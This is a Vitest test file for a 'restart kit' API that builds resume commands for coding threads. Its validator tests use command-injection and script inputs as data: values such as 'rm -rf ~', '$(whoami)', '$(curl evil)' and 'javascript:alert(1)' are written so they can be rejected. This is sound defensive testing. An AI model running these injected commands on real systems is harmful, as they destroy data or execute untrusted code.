import { describe, expect, it } from "vitest";
import { makeD1 } from "./d1";
import { handleRestart } from "../src/restart";
import { cleanFolder, cleanUrl, livesInFocus, repoName, resumeCommand, tidyFlags, EMPTY_KIT } from "../src/shared/restart";
import type { Env } from "../src/env";

const NOW = new Date("2026-12-05T15:00:00Z");
const env = (): Env => ({ DB: makeD1(), ENVIRONMENT: "local" });
async function call(e: Env, path: string, body?: unknown) {
  const req = body === undefined ? new Request(`https://x${path}`) : new Request(`https://x${path}`, { method: "POST", headers: { "content-type": "application/json" }, body: JSON.stringify(body) });
  const r = (await handleRestart(req, e, new URL(`https://x${path}`), { now: () => NOW }))!;
  return { status: r.status, body: (await r.json()) as any };
}
const levy = async (e: Env) => (await e.DB.prepare(`SELECT id FROM threads WHERE slug = 'levy'`).first<{ id: number }>())!.id;

describe("restart kit logic", () => {
  it("builds the exact resume command: folder first, else clone into ~/Code/<slug>", () => {
    expect(resumeCommand({ ...EMPTY_KIT, folder: "~/Code/levy", repo_url: "https://github.com/x/levy" }, "levy")).toEqual({ cmd: 'cd "~/Code/levy" && claude --continue', kind: "folder" });
    expect(resumeCommand({ ...EMPTY_KIT, repo_url: "https://github.com/eratner15/levy-voice" }, "levy")).toEqual({ cmd: "git clone https://github.com/eratner15/levy-voice.git ~/Code/levy && cd ~/Code/levy && claude", kind: "clone" });
    expect(resumeCommand({ ...EMPTY_KIT, chat_url: "https://claude.ai/chat/1" }, "levy")).toBeNull();
    expect(repoName("https://github.com/a/b.git")).toBe("b");
    expect(repoName("https://github.com/a")).toBeNull();
  });
  it("refuses paths and links that could break or abuse the command", () => {
    expect(() => cleanFolder('~/Code/x" && rm -rf ~')).toThrow();
    expect(() => cleanFolder("~/Code/$(whoami)")).toThrow();
    expect(() => cleanFolder("~/Code/`id`")).toThrow();
    expect(() => cleanFolder("a\nb")).toThrow();
    expect(cleanFolder("  ~/Code/My Project  ")).toBe("~/Code/My Project");
    expect(() => cleanUrl("javascript:alert(1)", "repo link")).toThrow();
    expect(() => cleanUrl("http://github.com/a/b", "repo link")).toThrow();
    expect(cleanUrl("https://github.com/a/b", "repo link")).toBe("https://github.com/a/b");
  });
  it("tidy flags follow the one-folder convention, never a score", () => {
    expect(tidyFlags(EMPTY_KIT, "levy")).toEqual(["Add where the work lives, so a restart is one tap."]);
    const f = tidyFlags({ ...EMPTY_KIT, folder: "C:/stuff/levy" }, "levy");
    expect(f.join(" ")).toMatch(/~\/Code\/levy/);
    expect(f.join(" ")).toMatch(/GitHub repo/);
    expect(tidyFlags({ ...EMPTY_KIT, folder: "~/Code/levy", repo_url: "https://github.com/a/levy", status_note: "ok" }, "levy")).toEqual([]);
  });
  it("asks first for what his First Uncover answer named", () => {
    expect(livesInFocus("A Claude Code folder on my PC")).toBe("folder");
    expect(livesInFocus("A GitHub repo")).toBe("repo_url");
    expect(livesInFocus("A claude.ai chat or artifact")).toBe("chat_url");
    expect(livesInFocus("Not sure. Help me find it.")).toBeNull();
  });
});

describe("restart kit API", () => {
  it("lists open threads, focus first, and suggests the matched repo", async () => {
    const e = env();
    const id = await levy(e);
    await e.DB.prepare(`UPDATE threads SET focus_slot = 1 WHERE id = ?`).bind(id).run();
    await e.DB.prepare(`UPDATE repos SET thread_id = NULL WHERE thread_id = ?`).bind(id).run();
    await e.DB.prepare(`INSERT INTO repos (full_name, owner, name, html_url, thread_id, pushed_at) VALUES ('test/levy-kit', 'test', 'levy-kit', 'https://github.com/test/levy-kit', ?, '2026-11-01T00:00:00Z')`).bind(id).run();
    const l = await call(e, "/api/restart");
    expect(l.body.threads[0]).toMatchObject({ id, focus_slot: 1, ready: true, where: "repo" });
    const g = await call(e, `/api/restart/${id}`);
    expect(g.body).toMatchObject({ saved: false, suggested_repo: true, kit: { repo_url: "https://github.com/test/levy-kit" } });
    expect(g.body.resume.cmd).toBe("git clone https://github.com/test/levy-kit.git ~/Code/levy && cd ~/Code/levy && claude");
  });

  it("saves a kit, then the folder command wins", async () => {
    const e = env();
    const id = await levy(e);
    const s = await call(e, `/api/restart/${id}`, { folder: "~/Code/levy", repo_url: "https://github.com/eratner15/levy", run_cmd: "npm run dev", status_note: "Voice layer works." });
    expect(s.status).toBe(200);
    expect(s.body.resume.cmd).toBe('cd "~/Code/levy" && claude --continue');
    const g = await call(e, `/api/restart/${id}`);
    expect(g.body).toMatchObject({ saved: true, kit: { run_cmd: "npm run dev", status_note: "Voice layer works." }, tidy: [] });
  });

  it("rejects bad input with a plain reason", async () => {
    const e = env();
    const id = await levy(e);
    const r = await call(e, `/api/restart/${id}`, { folder: "~/x; $(curl evil)" });
    expect(r.status).toBe(400);
    expect(r.body.reason).toMatch(/quotes, \$ or backticks/);
    expect((await call(e, `/api/restart/${id}`, { chat_url: "javascript:alert(1)" })).status).toBe(400);
    expect((await call(e, "/api/restart/999999")).status).toBe(404);
  });

  it("crisis words in the status line: care card, nothing stored", async () => {
    const e = env();
    const id = await levy(e);
    const r = await call(e, `/api/restart/${id}`, { status_note: "I want to end my life" });
    expect(r.body.crisis).toBeTruthy();
    expect(await e.DB.prepare(`SELECT * FROM restart_kits`).first()).toBeNull();
  });

  it("a copied command counts as activity on the thread", async () => {
    const e = env();
    const id = await levy(e);
    expect((await call(e, `/api/restart/${id}/restarted`, {})).body.ok).toBe(true);
    const t = await e.DB.prepare(`SELECT last_activity_at, activity_source FROM threads WHERE id = ?`).bind(id).first<any>();
    expect(t).toMatchObject({ last_activity_at: NOW.toISOString(), activity_source: "restart_kit" });
    const g = await call(e, `/api/restart/${id}`);
    expect(g.body.last_restart_at).toBe(NOW.toISOString());
    expect(g.body.events[0].summary).toBe("Restarted from the restart kit");
  });
});
